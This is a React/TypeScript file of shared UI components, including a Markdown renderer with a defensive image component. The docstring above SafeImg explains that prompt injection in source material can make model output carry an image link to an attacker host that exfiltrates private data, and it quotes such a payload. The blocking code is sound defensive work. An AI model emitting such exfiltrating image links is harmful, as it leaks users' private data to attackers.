// 基础 UI 组件。样式统一放在这里，页面里尽量只拼组件。
import type { ButtonHTMLAttributes, ReactNode } from "react";
import ReactMarkdown from "react-markdown";
import remarkGfm from "remark-gfm";
import { errorText } from "../api.ts";
import { machineColor, pct } from "../lib/format.ts";

export const inputCls =
  "block w-full rounded-lg border border-slate-300 bg-white px-3 py-2 text-base text-slate-900 " +
  "placeholder:text-slate-500 focus:border-indigo-500 focus:outline-none focus:ring-2 focus:ring-indigo-500/40 " +
  "disabled:opacity-60 dark:border-slate-600 dark:bg-slate-900 dark:text-slate-100 dark:placeholder:text-slate-400";

type Variant = "primary" | "secondary" | "danger" | "ghost";
type Size = "sm" | "md";

const VARIANTS: Record<Variant, string> = {
  primary:
    "bg-indigo-600 text-white hover:bg-indigo-700 active:bg-indigo-800 dark:bg-indigo-500 dark:hover:bg-indigo-400 dark:text-slate-950",
  secondary:
    "border border-slate-300 bg-white text-slate-800 hover:bg-slate-100 dark:border-slate-600 dark:bg-slate-800 dark:text-slate-100 dark:hover:bg-slate-700",
  danger:
    "border border-rose-300 bg-white text-rose-700 hover:bg-rose-50 dark:border-rose-700 dark:bg-slate-800 dark:text-rose-300 dark:hover:bg-rose-950",
  ghost: "text-slate-700 hover:bg-slate-100 dark:text-slate-200 dark:hover:bg-slate-800",
};

const SIZES: Record<Size, string> = {
  sm: "px-2.5 py-1 text-sm min-h-8",
  md: "px-4 py-2 text-base min-h-10",
};

export function Button({
  variant = "secondary",
  size = "md",
  className = "",
  type = "button",
  ...rest
}: ButtonHTMLAttributes<HTMLButtonElement> & { variant?: Variant; size?: Size }) {
  return (
    <button
      type={type}
      className={`inline-flex items-center justify-center gap-1 rounded-lg font-medium transition-colors disabled:cursor-not-allowed disabled:opacity-50 ${VARIANTS[variant]} ${SIZES[size]} ${className}`}
      {...rest}
    />
  );
}

export function Field({
  label,
  hint,
  children,
  className = "",
}: {
  label: ReactNode;
  hint?: ReactNode;
  children: ReactNode;
  className?: string;
}) {
  return (
    <label className={`block ${className}`}>
      <span className="mb-1 block text-sm font-medium text-slate-700 dark:text-slate-200">{label}</span>
      {children}
      {hint && <span className="mt-1 block text-xs text-slate-600 dark:text-slate-400">{hint}</span>}
    </label>
  );
}

export function Checkbox({
  label,
  checked,
  onChange,
  disabled,
  hint,
}: {
  label: ReactNode;
  checked: boolean;
  onChange: (v: boolean) => void;
  disabled?: boolean;
  hint?: ReactNode;
}) {
  return (
    <label className="flex items-start gap-2 py-1">
      <input
        type="checkbox"
        className="mt-1 size-5 shrink-0 accent-indigo-600"
        checked={checked}
        disabled={disabled}
        onChange={(e) => onChange(e.target.checked)}
      />
      <span>
        <span className="text-slate-800 dark:text-slate-100">{label}</span>
        {hint && <span className="block text-xs text-slate-600 dark:text-slate-400">{hint}</span>}
      </span>
    </label>
  );
}

export function Card({ children, className = "", testId }: { children: ReactNode; className?: string; testId?: string }) {
  return (
    <div
      className={`rounded-xl border border-slate-200 bg-white p-4 shadow-sm dark:border-slate-700 dark:bg-slate-900 ${className}`}
      data-testid={testId}
    >
      {children}
    </div>
  );
}

export function Section({
  title,
  actions,
  children,
  id,
}: {
  title: ReactNode;
  actions?: ReactNode;
  children: ReactNode;
  id?: string;
}) {
  const headingId = id ? `${id}-title` : undefined;
  return (
    <section className="mb-6" aria-labelledby={headingId} id={id}>
      <div className="mb-2 flex flex-wrap items-center justify-between gap-2">
        <h2 id={headingId} className="text-lg font-semibold text-slate-900 dark:text-slate-100">
          {title}
        </h2>
        {actions && <div className="flex flex-wrap gap-2">{actions}</div>}
      </div>
      {children}
    </section>
  );
}

export function PageTitle({ children, sub }: { children: ReactNode; sub?: ReactNode }) {
  return (
    <header className="mb-4">
      <h1 className="text-2xl font-bold text-slate-900 dark:text-slate-50">{children}</h1>
      {sub && <p className="mt-1 text-sm text-slate-600 dark:text-slate-400">{sub}</p>}
    </header>
  );
}

const TONES = {
  slate: "bg-slate-100 text-slate-800 dark:bg-slate-800 dark:text-slate-200",
  indigo: "bg-indigo-100 text-indigo-900 dark:bg-indigo-900/60 dark:text-indigo-100",
  green: "bg-emerald-100 text-emerald-900 dark:bg-emerald-900/60 dark:text-emerald-100",
  amber: "bg-amber-100 text-amber-900 dark:bg-amber-900/60 dark:text-amber-100",
  red: "bg-rose-100 text-rose-900 dark:bg-rose-900/60 dark:text-rose-100",
  sky: "bg-sky-100 text-sky-900 dark:bg-sky-900/60 dark:text-sky-100",
} as const;
export type Tone = keyof typeof TONES;

export function Badge({ children, tone = "slate", title }: { children: ReactNode; tone?: Tone; title?: string }) {
  return (
    <span
      title={title}
      className={`inline-flex items-center rounded-full px-2 py-0.5 text-xs font-medium whitespace-nowrap ${TONES[tone]}`}
    >
      {children}
    </span>
  );
}

export function MachineBadge({ name }: { name: string | null | undefined }) {
  if (!name) return null;
  return (
    <span
      title={`来源机器：${name}`}
      className={`inline-flex items-center gap-1 rounded-full px-2 py-0.5 text-xs font-medium whitespace-nowrap ${machineColor(name)}`}
    >
      <span aria-hidden="true">●</span>
      <span className="sr-only">来源机器 </span>
      {name}
    </span>
  );
}

export function ProgressBar({
  value,
  label,
  testId,
  size = "md",
}: {
  /** 0-1 */
  value: number;
  label: string;
  testId?: string;
  size?: "sm" | "md";
}) {
  const p = pct(value);
  return (
    <div className="flex items-center gap-2">
      <div
        role="progressbar"
        aria-label={label}
        aria-valuemin={0}
        aria-valuemax={100}
        aria-valuenow={p}
        aria-valuetext={`${p}%`}
        data-testid={testId}
        className={`flex-1 overflow-hidden rounded-full bg-slate-200 dark:bg-slate-700 ${size === "sm" ? "h-1.5" : "h-2.5"}`}
      >
        <div
          className={`h-full rounded-full transition-[width] duration-500 ${p >= 100 ? "bg-emerald-500" : "bg-indigo-600 dark:bg-indigo-400"}`}
          style={{ width: `${p}%` }}
        />
      </div>
      <span className="w-10 shrink-0 text-right text-xs tabular-nums text-slate-700 dark:text-slate-300" aria-hidden="true">
        {p}%
      </span>
    </div>
  );
}

export function ErrorText({ error }: { error: unknown }) {
  if (!error) return null;
  return (
    <p role="alert" className="mt-2 rounded-lg bg-rose-50 px-3 py-2 text-sm text-rose-800 dark:bg-rose-950 dark:text-rose-200">
      {typeof error === "string" ? error : errorText(error)}
    </p>
  );
}

export function Loading({ label = "加载中…" }: { label?: string }) {
  return (
    <p role="status" className="py-8 text-center text-slate-600 dark:text-slate-400">
      {label}
    </p>
  );
}

export function Empty({ children }: { children: ReactNode }) {
  return (
    <p className="rounded-xl border border-dashed border-slate-300 px-4 py-6 text-center text-sm text-slate-600 dark:border-slate-700 dark:text-slate-400">
      {children}
    </p>
  );
}

/**
 * 外站图片不自动加载，显示成链接：模型输出和知识库页面可能被原稿里的提示注入带出
 * `![](https://攻击者/?q=隐私)`，自动加载就等于把数据发出去。同源图片照常显示。
 */
export function SafeImg({ node: _node, src, alt, ...props }: { node?: unknown; src?: string | Blob; alt?: string }) {
  const url = typeof src === "string" ? src : "";
  let sameOrigin = false;
  try {
    sameOrigin = !!url && new URL(url, location.href).origin === location.origin;
  } catch {
    sameOrigin = false;
  }
  if (sameOrigin) return <img src={url} alt={alt ?? ""} loading="lazy" {...props} />;
  if (!/^https?:/i.test(url)) return <span className="text-slate-500">［图片：{alt || "无法显示"}］</span>;
  return (
    <a href={url} target="_blank" rel="noopener noreferrer nofollow">
      ［外站图片：{alt || new URL(url).hostname}，点开查看］
    </a>
  );
}

export function Markdown({ children }: { children: string }) {
  return (
    <div className="md">
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        components={{
          a: ({ node: _node, ...props }) => <a {...props} target="_blank" rel="noopener noreferrer" />,
          img: SafeImg,
        }}
      >
        {children}
      </ReactMarkdown>
    </div>
  );
}

/** 页面上的状态提示，读屏会念出来 */
export function LiveMessage({ children }: { children: ReactNode }) {
  return (
    <p role="status" aria-live="polite" className="min-h-5 text-sm text-emerald-700 dark:text-emerald-300">
      {children}
    </p>
  );
}
